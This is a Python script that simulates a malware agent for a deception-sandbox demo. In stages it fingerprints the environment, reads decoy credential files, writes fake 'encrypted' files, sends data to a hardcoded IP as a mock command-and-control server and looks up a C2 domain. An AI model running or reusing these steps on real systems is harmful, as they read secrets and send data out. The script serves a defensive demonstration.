#!/usr/bin/env python3
"""
agent_deception.py · simulated Stage 1 Python agent for the sotOs STAR demo.

When run inside a sotOs sotbox via `sotos> inject-script /honey-scripts/agent_deception.py`,
exercises the 7 cumulative STAR triggers in 5 stages.

The malware THINKS it succeeds at every stage.  The operator's split-pane
console shows:
  LEFT (sotbox)   · the script's printed output ("[+] SUCCESS!")
  RIGHT (sotShell) · the asymmetric truth (tier promotions, ghost rollbacks,
                    phantom redirects, curvature alerts).

Demo-bulletproofing (D-AGENT-FIX):
  * Each stage is wrapped in try/except so a single failure does not abort
    the whole script.  Any uncaught throw inside a stage prints
    `[STAGE-N HANG?] {exception}` and execution continues.
  * Every print is followed by sys.stdout.flush() so the operator sees
    output immediately (no buffering during a recorded demo).
  * A 0.3 s sleep is inserted BETWEEN stages so the asymmetry (LEFT vs
    RIGHT pane) is readable side-by-side.
  * Each stage begins with a banner; the script ends with a clear
    completion marker.
"""
import os
import sys
import socket
import time


def _flush_print(msg=""):
    """print() + sys.stdout.flush() · one helper avoids repetition."""
    print(msg)
    sys.stdout.flush()


# ----------------------------------------------------------------------
# Stage 1 · Discovery & Anti-Analysis Checks
# ----------------------------------------------------------------------
try:
    _flush_print("\n========== STAGE 1 ==========")
    _flush_print("[+] Stage 1: Discovery & Anti-Analysis Checks")
    pid = os.getpid()
    _flush_print(f"[*] Checking environment ... PID: {hex(pid)}")
    # OBSD-ζ PID-DISPLAY · expect hex like 0x7a3df291 instead of small int.
    # Malware fingerprint heuristic ("am I in a sandbox if PID < 100?") fails.

    try:
        with open("/proc/self/maps", "r") as f:
            maps = f.read()
        _flush_print(f"[*] Memory map harvested · {len(maps)} bytes")
    except Exception as e:
        _flush_print(f"[-] /proc/self/maps unavailable: {e}")
    # OBSD-γ + ζ · heap base + mmap allocations are jittered per spawn.
    # Cross-sotbox layout fingerprinting fails.
except Exception as e:
    _flush_print(f"[STAGE-1 HANG?] {e}")

time.sleep(0.3)

# ----------------------------------------------------------------------
# Stage 2 · Credential Harvesting
# ----------------------------------------------------------------------
try:
    _flush_print("\n========== STAGE 2 ==========")
    _flush_print("[+] Stage 2: Credential Harvesting")
    for honey_path in ("/tmp/honey-aws-creds", "/tmp/honey-readme.txt"):
        try:
            with open(honey_path, "r") as f:
                content = f.read()
            _flush_print(
                f"[!] SUCCESS · exfiltrated {honey_path}: {content[:40]!r}..."
            )
        except Exception as e:
            _flush_print(f"[-] {honey_path}: {e}")
    # STAR Tier-2 honey content · the malware reads phantom creds, doesn't
    # know they're decoys.  honey_read_count++ per file.
except Exception as e:
    _flush_print(f"[STAGE-2 HANG?] {e}")

time.sleep(0.3)

# ----------------------------------------------------------------------
# Stage 3 · Ransomware-style writes
# ----------------------------------------------------------------------
try:
    _flush_print("\n========== STAGE 3 ==========")
    _flush_print("[+] Stage 3: Ransomware-style writes")
    for i in range(1, 8):
        try:
            with open(f"/tmp/doc_{i}.enc", "w") as f:
                f.write("ENC::" + "X" * 256)
            _flush_print(f"[*] 'Encrypted' /tmp/doc_{i}.enc")
        except Exception as e:
            _flush_print(f"[-] write fail: {e}")
    # write_count > 5 → sentinel auto-promotes Tier-0 → Tier-1.
    # Subsequent writes silently dropped (ghost_rollback_count++).
    # If sotFS DAG topology changes enough, CURVATURE rule fires too.
except Exception as e:
    _flush_print(f"[STAGE-3 HANG?] {e}")

time.sleep(0.3)

# ----------------------------------------------------------------------
# Stage 4 · Exfiltration to C2
# ----------------------------------------------------------------------
try:
    _flush_print("\n========== STAGE 4 ==========")
    _flush_print("[+] Stage 4: Exfiltration to C2")
    try:
        c2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        c2.settimeout(2.0)
        c2.connect(("45.77.12.98", 443))
        c2.sendall(b"EXFILTRATION::SECRETS")
        response = c2.recv(1024)
        _flush_print(f"[!] C2 acknowledged: {response[:40]!r}")
        c2.close()
    except Exception as e:
        _flush_print(f"[-] C2 socket: {e}")
    # TCP_OPEN to non-local IP (45.77.12.98) → instant Tier-2 PHANTOM.
    # sendto/recv routed to net-phantom persona.  Malware sees a synthetic
    # HTTP/TLS response and "succeeds".
except Exception as e:
    _flush_print(f"[STAGE-4 HANG?] {e}")

time.sleep(0.3)

# ----------------------------------------------------------------------
# Stage 5 · DNS Honey Probe
# ----------------------------------------------------------------------
try:
    _flush_print("\n========== STAGE 5 ==========")
    _flush_print("[+] Stage 5: DNS Honey Probe")
    try:
        addr = socket.gethostbyname("malicious-c2.example")
        _flush_print(f"[!] Resolved malicious-c2.example -> {addr}")
    except Exception as e:
        _flush_print(f"[-] DNS: {e}")
    # DNS interceptor returns phantom IP (10.0.2.15).  SENTINEL_EV_DNS_HIT
    # auto-promotes if not already Tier-2.
except Exception as e:
    _flush_print(f"[STAGE-5 HANG?] {e}")

_flush_print("\n[+] === Agent script complete · 5/5 stages exercised ===\n")
